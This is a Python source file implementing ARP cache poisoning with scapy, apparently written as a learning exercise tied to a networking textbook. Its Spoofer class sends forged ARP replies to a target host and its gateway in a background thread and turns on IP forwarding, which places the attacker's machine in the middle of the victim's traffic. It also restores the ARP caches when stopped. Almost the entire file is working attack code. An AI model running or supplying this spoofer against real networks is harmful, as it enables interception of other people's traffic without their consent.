"""arpspoof.py: ARP Spoofing / Poisoning implementation"""

import threading
import time

from scapy.arch import get_if_hwaddr
from scapy.packet import Packet
from scapy.sendrecv import sendp

from .utils import *


# ---relevant concepts:---
# Layers:
#     The relevant tcp/ip layers, as defined by the textbook, are the network and
#     internet layers. In this implementation, raw Ethernet packets are constructed at the
#     network layer [Ether(...)] and sent as raw frames [sendp(...)]. In a successful attack, the victim machine's traffic is re-routed to
#     the attacker over the internet layer --> MITM.
#
#     ARP messaging sits "between" the two, since it connects the network layer to the internet layer, by facilitating
#     the routing of data via IP addresses on a local network to the corresponding hardware address.
#
#     In scapy, the layer abstraction is similar, but much more granular. Any given packet can be composed of multiple "Packet" types from
#     lowest layer to highest, where each layer up is the payload of the layer below (there's more to it than that, but for brevity...).
#     They are composed using the `/` operator:
#         - raw ethernet frame: Ether(src, dst) /
#         - IP packet: IP(src, dst) /
#         - UDP payload: UDP(sport, dport) / <some data, eg. DNS>


class Spoofer:
    """Spoof the default gateway (via full-duplex ARP cache poisoning) for a given target on the LAN.

    Threaded/async; continually send poisoned ARP "is-at" responses to the target AND gateway,
    as a daemon, until stopped. This positions _this_ client between the gateway and target, and
    threading allows a complete MITM attack to be performed within a single process, where a
    packet sniffer can run in paralell with a Spoofer.

    Attributes:
        target_ip: IPv4 address of the target host
        gateway_ip: IPv4 address of the gateway to spoof the identity of (to the victim)
        iface: network interface to perform spoofing from
        interval: interval between sending of poisoned ARP responses
        restore_count: number of packets to send when restoring ARP caches to normal
    """

    def __init__(
        self,
        target_ip: str,
        gateway_ip: str,
        iface: NetworkInterface | None = None,
        interval: float = 2.0,
        restore_count: int = 5,
        use_forwarding: bool = True,
    ) -> None:
        """Initialize Spoofer.

        Args:
            use_forwarding: Whether or not to use IPv4 forwarding to redirect outbound traffic.
                            No internet access for target during spoofing if False.
        """
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.iface = iface if iface is not None else conf.iface
        self.interval = interval  # seconds between re-poison bursts
        self.restore_count = (
            restore_count  # number of restoration packets sent when stopping
        )

        # threading
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()

        # resolve targets
        self.this_mac = get_if_hwaddr(self.iface)
        self.target_mac = resolve_mac(self.target_ip, self.iface)
        self.gateway_mac = resolve_mac(self.gateway_ip, self.iface)

        # ipv4 forwarding
        if use_forwarding:
            enable_ip_forwarding()

    def _build_arp_frames(self, poison: bool = True) -> list[Packet]:
        """Build a set ofraw Ether frames containing ARP payloads for the gateway and target.

        Args:
            poison: poison frames if True (spoofed identity), real frames if False

        Returns:
            A list containing both packets, in the form of [victim_frame, gateway_frame]
        """
        # use real values if poison is false
        victim_hwsrc = self.this_mac if poison else self.gateway_mac
        gateway_hwsrc = self.this_mac if poison else self.target_mac

        # builds raw ethernet frames with an ARP "is-at" (op) payload
        # psrc= src protocol addr (IP addr)
        # hwsrc= src hardware addr (MAC addr) .. the rest are self-explanatory
        victim_frame = Ether(src=victim_hwsrc, dst=self.target_mac) / ARP(
            op=ARP_IS_AT,
            psrc=self.gateway_ip,
            hwsrc=victim_hwsrc,
            pdst=self.target_ip,
            hwdst=self.target_mac,
        )
        gateway_frame = Ether(src=gateway_hwsrc, dst=self.gateway_mac) / ARP(
            op=ARP_IS_AT,
            psrc=self.target_ip,
            hwsrc=gateway_hwsrc,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
        )
        return [victim_frame, gateway_frame]

    def _poison(self) -> None:
        """Send poisoned ARP frames to gateway and target every `self.interval` seconds until stopped."""
        arp_frames = self._build_arp_frames(poison=True)

        while not self._stop.is_set():
            sendp(arp_frames, iface=self.iface)
            # effectively time.sleep() but interrupts when the thread stops
            self._stop.wait(self.interval)

    def start(self) -> None:
        """Begin poisoning both directions in a background thread."""
        if self._thread and self._thread.is_alive():
            raise RuntimeError("cannot start a Spoofer that is already running.")
        # daemon=True makes _poison exit with the main thread
        self._thread = threading.Thread(target=self._poison, daemon=True)
        self._thread.start()

    def _cure(self) -> None:
        """Construct and send restoring ARP frames and 'cure' the cache of the victim"""
        arp_frames = self._build_arp_frames(poison=False)
        for _ in range(self.restore_count):
            sendp(arp_frames, iface=self.iface)
            time.sleep(0.5)

    def stop(self) -> None:
        """Stop poisoning and restore both caches to their real mappings."""
        self._stop.set()
        if self._thread:
            self._thread.join()
            self._thread = None
            self._cure()
        enable_ip_forwarding(False)
